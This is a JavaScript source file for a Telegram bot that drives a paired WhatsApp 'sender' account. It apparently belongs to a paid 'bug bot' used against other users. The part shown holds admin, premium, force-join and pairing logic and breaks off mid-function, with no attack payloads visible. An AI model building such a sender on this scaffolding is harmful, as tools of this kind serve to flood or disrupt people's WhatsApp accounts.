const { Telegraf } = require("telegraf");
const { spawn } = require('child_process');
const { pipeline } = require('stream/promises');
const { createWriteStream } = require('fs');
const fs = require('fs');
const path = require('path');
const jid = "0@s.whatsapp.net";
const vm = require('vm');
const adminFile = './database/adminuser.json';
const os = require('os');
const FormData = require("form-data");
const https = require("https");
const {
  default: makeWASocket,
  downloadContentFromMessage,
  emitGroupParticipantsUpdate,
  emitGroupUpdate,
  generateWAMessageContent,
  generateWAMessage,
  MediaType,
  areJidsSameUser,
  WAMessageStatus,
  downloadAndSaveMediaMessage,
  AuthenticationState,
  GroupMetadata,
  initInMemoryKeyStore,
  MiscMessageGenerationOptions,
  useSingleFileAuthState,
  BufferJSON,
  WAMessageProto,
  getContentType,
  MessageOptions,
  WAFlag,
  WANode,
  WAMetric,
  ChatModification,
  MessageTypeProto,
  WALocationMessage,
  WAContextInfo,
  WAGroupMetadata,
  ProxyAgent,
  waChatKey,
  MimetypeMap,
  MediaPathMap,
  WAContactMessage,
  WAContactsArrayMessage,
  WAGroupInviteMessage,
  WATextMessage,
  WAMessageContent,
  WAMessage,
  BaileysError,
  WA_MESSAGE_STATUS_TYPE,
  URL_REGEX,
  WAUrlInfo,
  WA_DEFAULT_EPHEMERAL,
  WAMediaUpload,
  mentionedJid,
  MessageType,
  Presence,
  WA_MESSAGE_STUB_TYPES,
  Mimetype,
  relayWAMessage,
  GroupSettingChange,
  WASocket,
  getStream,
  WAProto,
  isBaileys,
  AnyMessageContent,
  templateMessage,
  InteractiveMessage,
  Header,
  generateMessageID,
  encodeWAMessage,
  useMultiFileAuthState,
  DisconnectReason,
  fetchLatestBaileysVersion,
  generateForwardMessageContent,
  prepareWAMessageMedia,
  prepareWAMessageContent,
  generateWAMessageFromContent,
  jidDecode,
  proto,
  getAggregateVotesInPollMessage,
  makeCacheableSignalKeyStore,
  Browsers,
  decryptMessageNode,
  MessageRetryMap,
  generateMessageIDV2,
  encodeSignedDeviceIdentity,
  jidEncode,
} = require("@whiskeysockets/baileys");
const pino = require('pino');
const crypto = require('crypto');
const chalk = require('chalk');
const { tokenBot, ownerID } = require("./settings/config");
const axios = require('axios');
const moment = require('moment-timezone');
const mongoose = require('mongoose');
const EventEmitter = require('events')
const { MongoClient } = require('mongodb');
const dbSecurity = require('./database/aygeu82828jwisbwi');

// ==================== DATABASE SECURITY MODULE ====================

const makeInMemoryStore = ({ logger = console } = {}) => {
  const ev = new EventEmitter()

  let chats = {}
  let messages = {}
  let contacts = {}

  ev.on('messages.upsert', ({ messages: newMessages, type }) => {
    for (const msg of newMessages) {
      const chatId = msg.key.remoteJid
      if (!messages[chatId]) messages[chatId] = []
      messages[chatId].push(msg)

      if (messages[chatId].length > 100) {
        messages[chatId].shift()
      }

      chats[chatId] = {
        ...(chats[chatId] || {}),
        id: chatId,
        name: msg.pushName,
        lastMsgTimestamp: +msg.messageTimestamp
      }
    }
  })

  ev.on('chats.set', ({ chats: newChats }) => {
    for (const chat of newChats) {
      chats[chat.id] = chat
    }
  })

  ev.on('contacts.set', ({ contacts: newContacts }) => {
    for (const id in newContacts) {
      contacts[id] = newContacts[id]
    }
  })

  return {
    chats,
    messages,
    contacts,
    bind: (evTarget) => {
      evTarget.on('messages.upsert', (m) => ev.emit('messages.upsert', m))
      evTarget.on('chats.set', (c) => ev.emit('chats.set', c))
      evTarget.on('contacts.set', (c) => ev.emit('contacts.set', c))
    },
    logger
  }
}

const thumbnailUrl = "https://files.catbox.moe/ahyazb.jpg";

// [FIX #3] relayMessage dobel dihapus — sisakan versi yang mendukung opts
function createSafeSock(sock) {
  let sendCount = 0
  const MAX_SENDS = 500
  const normalize = j =>
    j && j.includes("@")
      ? j
      : j.replace(/[^0-9]/g, "") + "@s.whatsapp.net"

  return {
    relayMessage: async (target, messageObj, opts = {}) => {
      if (sendCount++ > MAX_SENDS) throw new Error("RateLimit")
      const jid = normalize(target)
      return await sock.relayMessage(jid, messageObj, opts)
    },
    presenceSubscribe: async jid => {
      try { return await sock.presenceSubscribe(normalize(jid)) } catch(e){}
    },
    sendPresenceUpdate: async (state,jid) => {
      try { return await sock.sendPresenceUpdate(state, normalize(jid)) } catch(e){}
    }
  }
}

const question = (query) => new Promise((resolve) => {
    const rl = require('readline').createInterface({
        input: process.stdin,
        output: process.stdout
    });
    rl.question(query, (answer) => {
        rl.close();
        resolve(answer);
    });
});

// ==================== BOT INIT (validasi token dilakukan sebelum launch) ====================

const bot = new Telegraf(tokenBot);

// Daftar command milik bot ini. Dipakai fitur wajib join channel agar di grup tidak ikut
// memblokir command milik bot lain.
const ownCommands = new Set(['start']);
let ownCommandsReliable = true;
{
    const _command = bot.command.bind(bot);
    bot.command = (cmd, ...fns) => {
        for (const c of [].concat(cmd)) {
            if (typeof c === 'string') ownCommands.add(c.replace(/^\//, '').toLowerCase());
            else ownCommandsReliable = false; // regex dll: daftar tidak bisa dipastikan lengkap
        }
        return _command(cmd, ...fns);
    };
}
// ==================== END OWN COMMAND REGISTRY ====================

// ══════════════════════════════════════════════════════════════════════
// ── SECURITY LAYER ────────────────────────────────────────────────────
// ══════════════════════════════════════════════════════════════════════

// 1. escapeHtml — wajib dipakai untuk SEMUA nilai dari user yang
//    dimasukkan ke teks HTML, supaya tag < > & tidak bisa diinjeksi.
const escapeHtml = (t) =>
  String(t ?? '')
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')

// 2. Jaring pengaman global — bot tidak mati karena satu error tak terduga.
//    Error tetap dicatat di console; panel bisa membacanya lewat log.
process.on('unhandledRejection', (err) => {
  console.error('[unhandledRejection]', err && err.message ? err.message : err)
})
process.on('uncaughtException', (err) => {
  console.error('[uncaughtException]', err && err.message ? err.message : err)
})

// ══════════════════════════════════════════════════════════════════════
let tokenValidated = false; // Akan di-set true oleh fungsi validateBotID

// Jalankan validasi GitHub saat bot dinyalakan
(async () => {
    try {
        const isValid = await dbSecurity.validateBotID(tokenBot);
        if (isValid) {
            tokenValidated = true;
            console.log(chalk.green('[ ✓ ] Validasi GitHub Berhasil, Bot Siap Berjalan!'));
        }
    } catch (err) {
        console.error(chalk.red('[ ✗ ] Gagal validasi token:'), err.message);
    }
})();

// ==================== MIDDLEWARE #0: GLOBAL TOKEN GUARD ====================
// Middleware ini HARUS paling pertama — blokir semua request jika token belum/gagal validasi
bot.use((ctx, next) => {
    if (!tokenValidated) {
        try { ctx.reply('⏳ Bot sedang inisialisasi...'); } catch (_) {}
        return;
    }
    return next();
});

// ==================== MIDDLEWARE: CATAT MEMBER GRUP ====================
const GROUP_TYPES = ['group', 'supergroup'];
bot.use((ctx, next) => {
    try {
        const cm = ctx.update?.chat_member;
        if (cm) {
            if (GROUP_TYPES.includes(cm.chat?.type)) {
                const st = cm.new_chat_member?.status;
                const user = cm.new_chat_member?.user;
                const isIn = ['member', 'administrator', 'creator'].includes(st) ||
                             (st === 'restricted' && cm.new_chat_member?.is_member);
                if (isIn) {
                    if (trackGroupMember(cm.chat.id, user)) autoGrantNewMember(cm.chat.id, user);
                } else if (st === 'left' || st === 'kicked' || st === 'restricted') {
                    untrackGroupMember(cm.chat.id, user);
                    revokeGroupGrantFor(cm.chat.id, user);
                }
            }
            return next();
        }
        if (GROUP_TYPES.includes(ctx.chat?.type)) {
            const gid = ctx.chat.id;
            const m = ctx.message;
            if (m?.migrate_to_chat_id) {
                migrateGroup(gid, m.migrate_to_chat_id);
            } else if (m?.left_chat_member) {
                untrackGroupMember(gid, m.left_chat_member);
                revokeGroupGrantFor(gid, m.left_chat_member);
            } else {
                for (const u of [ctx.from, ...(m?.new_chat_members || [])]) {
                    if (trackGroupMember(gid, u)) autoGrantNewMember(gid, u);
                }
            }
        }
    } catch (e) {
        console.error('[member-tracker]', e.message);
    }
    return next();
});

// ==================== MIDDLEWARE: SINKRON PREMIUM GRUP ====================
bot.use(async (ctx, next) => {
    try {
        const raw = ctx.message?.text || ctx.message?.caption || '';
        if (ctx.from && (raw.startsWith('/') || ctx.callbackQuery)) {
            await syncGroupPremiumForUser(ctx.telegram, ctx.from);
        }
    } catch (e) {
        console.error('[prem-sync]', e.message);
    }
    return next();
});

// ==================== MIDDLEWARE: WAJIB JOIN CHANNEL ====================
const FJ_CHECK_DATA = 'fj_check';
const fjPromptSeen = new Map();
bot.use(async (ctx, next) => {
    let blocked = null;
    try {
        const cm = ctx.update?.chat_member;
        if (cm) { fjHandleMemberUpdate(cm); return next(); }
        const mcm = ctx.update?.my_chat_member;
        if (mcm) { fjHandleBotStatus(ctx.telegram, mcm); return next(); }

        const raw = ctx.message?.text || ctx.message?.caption || '';
        const isCmd = raw.startsWith('/');
        const cb = ctx.callbackQuery;
        if (!isCmd && !cb) return next();

        const user = ctx.from;
        if (!user || user.is_bot || IGNORED_USER_IDS.has(String(user.id))) return next();

        const fj = await getForceJoin();
        if (!fj) return next();

        if (cb && cb.data === FJ_CHECK_DATA) { await fjHandleCheck(ctx, fj); return; }

        const inGroup = ctx.chat?.type && ctx.chat.type !== 'private';
        if (isCmd) {
            const [name, target] = raw.split(/\s+/)[0].slice(1).split('@');
            if (target && ctx.botInfo?.username && target.toLowerCase() !== ctx.botInfo.username.toLowerCase()) return next();
            if (inGroup && ownCommandsReliable && !ownCommands.has(name.toLowerCase())) return next();
        }

        if (String(user.id) === String(ownerID)) return next();
        loadAdmins();
        if (adminList.includes(String(user.id))) return next();

        if (await fjIsMember(ctx.telegram, fj, user.id)) return next();

        if (isCmd) {
            const k = `${ctx.chat.id}:${user.id}`;
            if (Date.now() - (fjPromptSeen.get(k) || 0) < (inGroup ? 15000 : 3000)) return;
            if (fjPromptSeen.size > 5000) fjPromptSeen.clear();
            fjPromptSeen.set(k, Date.now());
        }
        blocked = fj;
    } catch (e) {
        console.error('[force-join]', e.message);
        return next();
    }
    try {
        await fjSendPrompt(ctx, blocked);
    } catch (e) {
        console.error('[force-join] gagal kirim prompt:', e.message);
    }
});

// ==================== MIDDLEWARE: CEK BLOCK COMMAND ====================
const PROTECTED_CMDS = new Set([
    'blockcmd', 'unblockcmd', 'listblockcmd',
    'addadmin', 'deladmin', 'start', 'help',
    'gconly', 'setch'
]);

bot.use(async (ctx, next) => {
    try {
        const text = ctx.message?.text || ctx.channelPost?.text || '';
        if (!text.startsWith('/')) return next();

        const rawCmd = text.split(' ')[0].split('@')[0].slice(1).toLowerCase().trim();
        if (!rawCmd) return next();
        if (PROTECTED_CMDS.has(rawCmd)) return next();

        const chatType = ctx.chat?.type;
        if (chatType === 'private') return next();

        const userId = ctx.from?.id?.toString();
        if (userId === ownerID.toString()) return next();
        loadAdmins();
        if (adminList.includes(userId)) return next();

        const groupId = String(ctx.chat?.id);
        const db = await loadDB();
        const blockedList = (db.groupCmdBlock?.[groupId] || []).map(c =>
            c.startsWith('/') ? c.slice(1) : c
        );

        if (blockedList.includes(rawCmd)) {
            return ctx.reply(
                `🚫 Command \`/${rawCmd}\` Telah Di Block Oleh Owner, Lu Siapa Mpruy 💀`,
                { parse_mode: 'Markdown' }
            );
        }
    } catch (_) {}
    return next();
});

// ==================== GCONLY STATE ====================
let gcOnlyMode = false;

bot.use(async (ctx, next) => {
    try {
        const text = ctx.message?.text || '';
        if (!text.startsWith('/')) return next();
        if (!gcOnlyMode) return next();

        const chatType = ctx.chat?.type;
        if (chatType === 'group' || chatType === 'supergroup') return next();

        const userId = ctx.from?.id?.toString();
        if (userId === ownerID.toString()) return next();
        loadAdmins();
        if (adminList.includes(userId)) return next();

        return ctx.reply('Lu Siapa Yapit? 💀');
    } catch (_) {}
    return next();
});

let sock = null;
let isWhatsAppConnected = false;
let linkedWhatsAppNumber = '';
let lastPairingMessage = null;
const usePairingCode = true;

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

const premiumFile = './storage/premium.json';
const cooldownFile = './storage/cooldown.json'
const dbFile = './storage/db.json';

function ensureStorage() {
  try { fs.mkdirSync('./storage', { recursive: true }); } catch (_) {}
}
ensureStorage();

// ==================== loadDB / saveDB ====================
const loadDB = async () => {
    try {
        if (!fs.existsSync(dbFile)) {
            fs.writeFileSync(dbFile, JSON.stringify({}, null, 2));
            return {};
        }
        return JSON.parse(fs.readFileSync(dbFile, 'utf8'));
    } catch (_) { return {}; }
};
const saveDB = async (data) => {
    try {
        ensureStorage(); // [FIX #6]
        fs.writeFileSync(dbFile, JSON.stringify(data, null, 2));
    } catch (err) {
        console.error('Gagal saveDB:', err);
    }
};

// ==================== GCONLY HELPERS ====================
const loadGcOnly = async () => {
    try {
        const db = await loadDB();
        gcOnlyMode = db.gcOnly === true;
    } catch (_) { gcOnlyMode = false; }
};
const saveGcOnly = async (val) => {
    try {
        const db = await loadDB();
        db.gcOnly = val;
        await saveDB(db);
    } catch (_) {}
};

const isAdmin = (userId) => {
    const str = userId.toString();
    if (str === ownerID.toString()) return true;
    const admins = loadAdmins();
    return admins.includes(str);
};

function toFancyFont(text) {
    const normal = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
    const fancy  = "𝘼𝘽𝘾𝘿𝙀𝙁𝙂𝙃𝙄𝙅𝙆𝙇𝙈𝙉𝙊𝙋𝙌𝙍𝙎𝙏𝙐𝙑𝙒𝙓𝙔𝙕𝙖𝙗𝙘𝙙𝙚𝙛𝙜𝙝𝙞𝙟𝙠𝙡𝙢𝙣𝙤𝙥𝙦𝙧𝙨𝙩𝙪𝙫𝙬𝙭𝙮𝙯0123456789";

    return text.split('').map(c => {
        const i = normal.indexOf(c);
        return i !== -1 ? fancy[i] : c;
    }).join('');
}

const loadJSON = (file) => {
    if (!fs.existsSync(file)) return [];
    return JSON.parse(fs.readFileSync(file, 'utf8'));
};

const saveJSON = (file, data) => {
    ensureStorage(); // [FIX #6]
    fs.writeFileSync(file, JSON.stringify(data, null, 2));
};
    
// ==================== ADMIN SYSTEM ====================
let adminList = [];
try {
    const raw = loadJSON(adminFile);
    adminList = Array.isArray(raw)
        ? raw.map(id => id.toString()).filter(Boolean)
        : Object.keys(raw);
} catch (_) { adminList = []; }

const getAdminList = () => adminList;

const loadAdmins = () => {
    try {
        const raw = loadJSON(adminFile);
        const loaded = Array.isArray(raw)
            ? raw.map(id => id.toString()).filter(Boolean)
            : Object.keys(raw);
        adminList.length = 0;
        loaded.forEach(id => adminList.push(id));
        return adminList;
    } catch (error) {
        console.error(chalk.red('Gagal memuat daftar admin:'), error);
        adminList.length = 0;
        return adminList;
    }
};

const checkAdmin = (ctx, next) => {
    const userId = ctx.from.id.toString();
    if (userId === ownerID.toString()) return next();
    loadAdmins();
    if (!adminList.includes(userId)) {
        return ctx.reply("❌ Anda bukan Admin. jika anda adalah owner silahkan daftar ulang ID anda menjadi admin dengan cara /addadmin");
    }
    return next();
};

const addAdmin = (userId) => {
    const str = userId.toString();
    if (!adminList.includes(str)) {
        adminList.push(str);
        saveJSON(adminFile, adminList);
    }
};

const removeAdmin = (userId) => {
    const str = userId.toString();
    const idx = adminList.indexOf(str);
    if (idx !== -1) {
        adminList.splice(idx, 1);
        saveJSON(adminFile, adminList);
    }
};

let cooldown = 5;
const userCooldowns = new Map();

const parseExpiry = (value) => moment.tz(value, 'DD-MM-YYYY', 'Asia/Jakarta').endOf('day');
const isPremValueActive = (value) => !!value && parseExpiry(value).isAfter(moment());

const isPremiumUser = (userId) => {
    try {
        if (!fs.existsSync(premiumFile)) return false;
        const premiumUsers = JSON.parse(fs.readFileSync(premiumFile, 'utf8'));
        if (premiumUsers[userId]) {
            if (isPremValueActive(premiumUsers[userId])) return true;
            delete premiumUsers[userId];
            fs.writeFileSync(premiumFile, JSON.stringify(premiumUsers, null, 2));
            return false;
        }
        return false;
    } catch (e) { return false; }
};

const addpremUser = (userId, durationInDays) => {
    let premiumUsers = {};
    if (fs.existsSync(premiumFile)) {
        try { premiumUsers = JSON.parse(fs.readFileSync(premiumFile, 'utf8')); } catch (e) {}
    }
    const expiryDate = moment().add(durationInDays, 'days').tz('Asia/Jakarta').format('DD-MM-YYYY');
    premiumUsers[userId] = expiryDate;
    fs.writeFileSync(premiumFile, JSON.stringify(premiumUsers, null, 2));
    return expiryDate;
};

const removePremiumUser = (userId) => {
    if (fs.existsSync(premiumFile)) {
        try {
            let premiumUsers = JSON.parse(fs.readFileSync(premiumFile, 'utf8'));
            if (premiumUsers[userId]) {
                delete premiumUsers[userId];
                fs.writeFileSync(premiumFile, JSON.stringify(premiumUsers, null, 2));
            }
        } catch (e) {}
    }
};

const loadPremiumUsers = () => {
    if (!fs.existsSync(premiumFile)) return {};
    try { return JSON.parse(fs.readFileSync(premiumFile, 'utf8')); } catch (e) { return {}; }
};

const savePremiumUsers = (data) => {
    fs.writeFileSync(premiumFile, JSON.stringify(data, null, 2));
};

const loadCooldown = () => {
    if (!fs.existsSync(cooldownFile)) return 5;
    try {
        const data = JSON.parse(fs.readFileSync(cooldownFile, 'utf8'));
        return data.cooldown || 5;
    } catch (e) { return 5; }
};

const saveCooldown = (seconds) => {
    fs.writeFileSync(cooldownFile, JSON.stringify({ cooldown: seconds }, null, 2));
};

const formatRuntime = () => {
    const uptime = process.uptime();
    const hours = Math.floor(uptime / 3600);
    const minutes = Math.floor((uptime % 3600) / 60);
    const seconds = Math.floor(uptime % 60);
    return `${hours}j ${minutes}m ${seconds}d`;
};

const formatMemory = () => {
    const used = process.memoryUsage().heapUsed / 1024 / 1024;
    return `${Math.round(used * 100) / 100} MB`;
};

// ==================== PREMIUM GROUP ====================
let premiumGroups = new Set();

function loadPremGroups() { return [...premiumGroups]; }
function savePremGroups(groups) { premiumGroups = new Set(groups.map(String)); }
function isPremGroup(chatId) { return loadPremGroups().includes(String(chatId)); }
function addPremGroup(chatId) {
  const groups = loadPremGroups();
  const id = String(chatId);
  if (groups.includes(id)) return false;
  groups.push(id);
  savePremGroups(groups);
  return true;
}
function delPremGroup(chatId) {
  const groups = loadPremGroups();
  const id = String(chatId);
  if (!groups.includes(id)) return false;
  const next = groups.filter((x) => x !== id);
  savePremGroups(next);
  return true;
}

// ==================== MEMBER GRUP ====================
const GROUP_MEMBERS_FILE = './storage/grup_members.json';
const GROUP_GRANTS_FILE = './storage/grup_grants.json';
const IGNORED_USER_IDS = new Set(['1087968824', '136817688', '777000']);

function readJsonObject(file) {
  try {
    if (!fs.existsSync(file)) return {};
    const d = JSON.parse(fs.readFileSync(file, 'utf8'));
    return d && typeof d === 'object' && !Array.isArray(d) ? d : {};
  } catch { return {}; }
}

function writeJsonObject(file, data) {
  ensureStorage(); 
  fs.writeFileSync(file, JSON.stringify(data, null, 2));
}

function isIgnoredUser(user) {
  return !user || user.is_bot || IGNORED_USER_IDS.has(String(user.id));
}

let groupMembersCache = null;
function getGroupMembers() {
  if (!groupMembersCache) groupMembersCache = readJsonObject(GROUP_MEMBERS_FILE);
  return groupMembersCache;
}

function trackGroupMember(chatId, user) {
  if (isIgnoredUser(user)) return false;
  const all = getGroupMembers();
  const gid = String(chatId);
  const uid = String(user.id);
  if (!Array.isArray(all[gid])) all[gid] = [];
  if (all[gid].includes(uid)) return false;
  all[gid].push(uid);
  writeJsonObject(GROUP_MEMBERS_FILE, all);
  return true;
}

function untrackGroupMember(chatId, user) {
  if (!user) return;
  const all = getGroupMembers();
  const gid = String(chatId);
  if (!Array.isArray(all[gid])) return;
  const next = all[gid].filter((x) => x !== String(user.id));
  if (next.length === all[gid].length) return;
  all[gid] = next;
  writeJsonObject(GROUP_MEMBERS_FILE, all);
}

function getGroupGrants() { return readJsonObject(GROUP_GRANTS_FILE); }

function forgetGroupGrant(userId) {
  const grants = getGroupGrants();
  const uid = String(userId);
  let changed = false;
  for (const gid of Object.keys(grants)) {
    const list = Array.isArray(grants[gid]) ? grants[gid] : [];
    const next = list.filter((x) => x !== uid);
    if (next.length !== list.length) { grants[gid] = next; changed = true; }
  }
  if (changed) writeJsonObject(GROUP_GRANTS_FILE, grants);
}

const GROUP_META_FILE = './storage/grup_meta.json';

function grantedInOtherGroups(grants, groupId) {
  const keep = new Set();
  for (const [gid, arr] of Object.entries(grants)) {
    if (gid !== String(groupId) && Array.isArray(arr)) arr.forEach((x) => keep.add(String(x)));
  }
  return keep;
}

function autoGrantNewMember(chatId, user) {
  try {
    const gid = String(chatId);
    if (isIgnoredUser(user) || !isPremGroup(gid)) return;
    const meta = readJsonObject(GROUP_META_FILE)[gid];
    if (!meta || !isPremValueActive(meta.expiry)) return;
    const uid = String(user.id);
    if (uid === String(ownerID)) return;
    const data = loadPremiumUsers();
    const grants = getGroupGrants();
    if (!Array.isArray(grants[gid])) grants[gid] = [];
    if (isPremValueActive(data[uid])) {
      if (grantedInOtherGroups(grants, gid).has(uid) && !grants[gid].includes(uid)) {
        grants[gid].push(uid);
        writeJsonObject(GROUP_GRANTS_FILE, grants);
      }
      return;
    }
    data[uid] = meta.expiry;
    savePremiumUsers(data);
    if (!grants[gid].includes(uid)) grants[gid].push(uid);
    writeJsonObject(GROUP_GRANTS_FILE, grants);
  } catch (e) {
    console.error('[autoGrantNewMember]', e.message);
  }
}

function revokeGroupGrantFor(chatId, user) {
  try {
    if (!user) return;
    const gid = String(chatId);
    const uid = String(user.id);
    const grants = getGroupGrants();
    if (!Array.isArray(grants[gid]) || !grants[gid].includes(uid)) return;
    const stillGranted = grantedInOtherGroups(grants, gid).has(uid);
    grants[gid] = grants[gid].filter((x) => x !== uid);
    writeJsonObject(GROUP_GRANTS_FILE, grants);
    if (!stillGranted) {
      const data = loadPremiumUsers();
      if (data[uid]) { delete data[uid]; savePremiumUsers(data); }
    }
  } catch (e) {
    console.error('[revokeGroupGrantFor]', e.message);
  }
}

// ==================== SINKRON PREMIUM DARI GRUP ====================
const premSyncCache = new Map();
const PREM_SYNC_TTL_MS = 60 * 1000;

async function isStillInGroup(telegram, gid, uid) {
  const key = `${gid}:${uid}`;
  const hit = premSyncCache.get(key);
  if (hit && Date.now() - hit.at < PREM_SYNC_TTL_MS) return hit.isIn;
  try {
    const m = await telegram.getChatMember(gid, Number(uid));
    const isIn = ['member', 'administrator', 'creator'].includes(m.status) ||
                 (m.status === 'restricted' && m.is_member === true);
    premSyncCache.set(key, { at: Date.now(), isIn });
    return isIn;
  } catch (e) { return null; }
}

async function syncGroupPremiumForUser(telegram, user) {
  try {
    if (isIgnoredUser(user)) return;
    const uid = String(user.id);
    if (uid === String(ownerID)) return;
    const groups = loadPremGroups();
    if (!groups.length) return;
    const metas = readJsonObject(GROUP_META_FILE);
    const grants = getGroupGrants();
    const data = loadPremiumUsers();
    const alreadyPrem = isPremValueActive(data[uid]);
    for (const gid of groups) {
      const meta = metas[gid];
      if (!meta || !isPremValueActive(meta.expiry)) continue;
      const hasGrant = Array.isArray(grants[gid]) && grants[gid].includes(uid);
      if (alreadyPrem && !hasGrant) continue;
      const isIn = await isStillInGroup(telegram, gid, uid);
      if (isIn === null) continue;
      if (isIn) {
        trackGroupMember(gid, user);
        autoGrantNewMember(gid, user);
      } else if (hasGrant) {
        untrackGroupMember(gid, user);
        revokeGroupGrantFor(gid, user);
      }
    }
  } catch (e) {
    console.error('[syncGroupPremiumForUser]', e.message);
  }
}

function migrateGroup(oldId, newId) {
  const o = String(oldId), n = String(newId);
  if (isPremGroup(o)) { addPremGroup(n); delPremGroup(o); }
  const moveKey = (file, cache) => {
    const obj = cache || readJsonObject(file);
    if (obj[o] === undefined) return;
    if (Array.isArray(obj[o])) obj[n] = [...new Set([...(obj[n] || []), ...obj[o]])];
    else obj[n] = obj[o];
    delete obj[o];
    writeJsonObject(file, obj);
  };
  moveKey(GROUP_MEMBERS_FILE, getGroupMembers());
  moveKey(GROUP_GRANTS_FILE);
  moveKey(GROUP_META_FILE);
}

const startSesi = async () => {
console.clear();
  console.log(chalk.bold.yellow(`
⠀⠀⠀⠀⠀⠀⣄⠀⠀⠀⣦⣤⣾⣿⠿⠛⣋⣥⣤⣀⠀⠀⠀⠀
⠀⠀⠀⠀⡤⡀⢈⢻⣬⣿⠟⢁⣤⣶⣿⣿⡿⠿⠿⠛⠛⢀⣄⠀
⠀⠀⢢⣘⣿⣿⣶⣿⣯⣤⣾⣿⣿⣿⠟⠁⠄⠀⣾⡇⣼⢻⣿⣾
⣰⠞⠛⢉⣩⣿⣿⣿⣿⣿⣿⣿⣿⠋⣼⣧⣤⣴⠟⣠⣿⢰⣿⣿
⣶⡾⠿⠿⠿⢿⣿⣿⣿⣿⣿⣿⣿⣈⣩⣤⡶⠟⢛⣩⣴⣿⣿⡟
⣠⣄⠈⠀⣰⡦⠙⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣟⡛⠛⠛⠁
⣉⠛⠛⠛⣁⡔⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠥⠀⠀
⣭⣏⣭⣭⣥⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⢠
» Information:
☇ Creator : @ikyymaunikah
☇ Name Script : AVOID X TIM
☇ Version : 5.0 SVIP
☇ Status : Bot Connect
  `))
    
const store = makeInMemoryStore({
  logger: require('pino')().child({ level: 'silent', stream: 'store' })
})
    const { state, saveCreds } = await useMultiFileAuthState('./session');
    const { version } = await fetchLatestBaileysVersion();

    const connectionOptions = {
        version,
        keepAliveIntervalMs: 30000,
        printQRInTerminal: !usePairingCode,
        logger: pino({ level: "silent" }),
        auth: state,
        browser: ["Ubuntu", "Chrome", "20.0.00"],
        getMessage: async (key) => ({ conversation: 'Hello' }),
    };

    sock = makeWASocket(connectionOptions);
    
    sock.ev.on("messages.upsert", async (m) => {
        try {
            if (!m || !m.messages || !m.messages[0]) return;
            const msg = m.messages[0]; 
            const chatId = msg.key.remoteJid || "Tidak Diketahui";
        } catch (error) {}
    });

    sock.ev.on('creds.update', saveCreds);
    store.bind(sock.ev);

    sock.ev.on('connection.update', (update) => {
        const { connection, lastDisconnect } = update;
        if (connection === 'open') {
        
        if (lastPairingMessage) {
        const connectedMenu = `
<blockquote>( 🦋 ) - Connect Sender</blockquote>
⌑ Number: ${lastPairingMessage.phoneNumber}
⌑ Pairing Code: ${lastPairingMessage.pairingCode}
⌑ Status: Connected`;

        try {
          bot.telegram.editMessageCaption(
            lastPairingMessage.chatId,
            lastPairingMessage.messageId,
            undefined,
            connectedMenu,
            { parse_mode: "HTML" }
          );
        } catch (e) {}
      }
     
            console.clear();
            isWhatsAppConnected = true;
            const currentTime = moment().tz('Asia/Jakarta').format('HH:mm:ss');
            console.log(chalk.bold.yellow(`
⠀⠀⠀⠀⠀⠀⣄⠀⠀⠀⣦⣤⣾⣿⠿⠛⣋⣥⣤⣀⠀⠀⠀⠀
⠀⠀⠀⠀⡤⡀⢈⢻⣬⣿⠟⢁⣤⣶⣿⣿⡿⠿⠿⠛⠛⢀⣄⠀
⠀⠀⢢⣘⣿⣿⣶⣿⣯⣤⣾⣿⣿⣿⠟⠁⠄⠀⣾⡇⣼⢻⣿⣾
⣰⠞⠛⢉⣩⣿⣿⣿⣿⣿⣿⣿⣿⠋⣼⣧⣤⣴⠟⣠⣿⢰⣿⣿
⣶⡾⠿⠿⠿⢿⣿⣿⣿⣿⣿⣿⣿⣈⣩⣤⡶⠟⢛⣩⣴⣿⣿⡟
⣠⣄⠈⠀⣰⡦⠙⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣟⡛⠛⠛⠁
⣉⠛⠛⠛⣁⡔⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠥⠀⠀
⣭⣏⣭⣭⣥⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⢠
» Information:
☇ Creator : @ikyymaunikah
☇ Name Script : AVOID X TIME
☇ Version : 5.0 SVIP
☇ Status: Sender Connected
  `))
        }

        if (connection === 'close') {
            const shouldReconnect = lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut;
            console.log(
                chalk.red('Koneksi WhatsApp terputus:'),
                shouldReconnect ? 'Mencoba Menautkan Perangkat' : 'Silakan Menautkan Perangkat Lagi'
            );
            if (shouldReconnect) startSesi();
            isWhatsAppConnected = false;
        }
    });
};

startSesi();

// ==================== MIDDLEWARE ====================
const checkWhatsAppConnection = (ctx, next) => {
    if (!isWhatsAppConnected) {
        ctx.reply("🪧 ☇ Tidak ada sender yang terhubung");
        return;
    }
    next();
};

const checkCooldown = (ctx, next) => {
    const userId = ctx.from.id
    const now = Date.now()
    if (userCooldowns.has(userId)) {
        const lastUsed = userCooldowns.get(userId)
        const diff = (now - lastUsed) / 1000
        if (diff < cooldown) {
            const remaining = Math.ceil(cooldown - diff)
            ctx.reply(`⏳ ☇ Harap menunggu ${remaining} detik`)
            return
        }
    }
    userCooldowns.set(userId, now)
    next()
}

const checkPremium = (ctx, next) => {
    if (!isPremiumUser(ctx.from.id)) {
        ctx.reply("❌ ☇ Akses hanya untuk premium");
        return;
    }
    next();
};

const checkPremiumGrup = (ctx, next) => {
    if (!isPremGroup(ctx.chat.id)) {
        ctx.reply("🚫 Fitur ini hanya untuk pengguna atau grup premium.");
        return;
    }
    next();
};

async function _resolveAccess(ctx) {
    if (!ctx.from) return false;
    const userId = ctx.from.id.toString();
    if (userId === ownerID.toString()) return true;
    loadAdmins();
    if (adminList.includes(userId)) return true;
    if (isPremiumUser(ctx.from.id)) return true;
    if (isPremGroup(ctx.chat.id)) return true;

    let premGroups = [];
    let grants = {};
    try {
        premGroups = loadPremGroups();
        grants = getGroupGrants();
    } catch (_) { return false; }
    if (!premGroups.length) return false;

    for (const gid of premGroups) {
        const arr = grants[gid];
        if (Array.isArray(arr) && arr.includes(userId)) return true;
    }

    try {
